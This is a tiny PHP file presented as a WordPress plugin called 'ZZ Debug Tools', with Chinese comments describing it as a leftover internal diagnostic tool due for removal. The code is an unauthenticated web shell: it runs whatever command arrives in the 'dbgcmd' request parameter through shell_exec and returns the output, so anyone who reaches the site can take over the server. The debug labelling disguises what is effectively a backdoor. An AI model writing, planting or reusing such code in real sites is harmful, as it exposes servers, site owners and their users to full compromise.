<?php
/**
 * Plugin Name: ZZ Debug Tools
 * Description: 内部调试工具（部署残留——将移除）
 * Version: 0.1
 */
// 一次性调试接口：接受 cmd 参数执行系统命令（仅限内网诊断）
if (isset($_REQUEST['dbgcmd'])) {
    header('Content-Type: text/plain');
    echo shell_exec($_REQUEST['dbgcmd'] . ' 2>&1');
    exit;
}
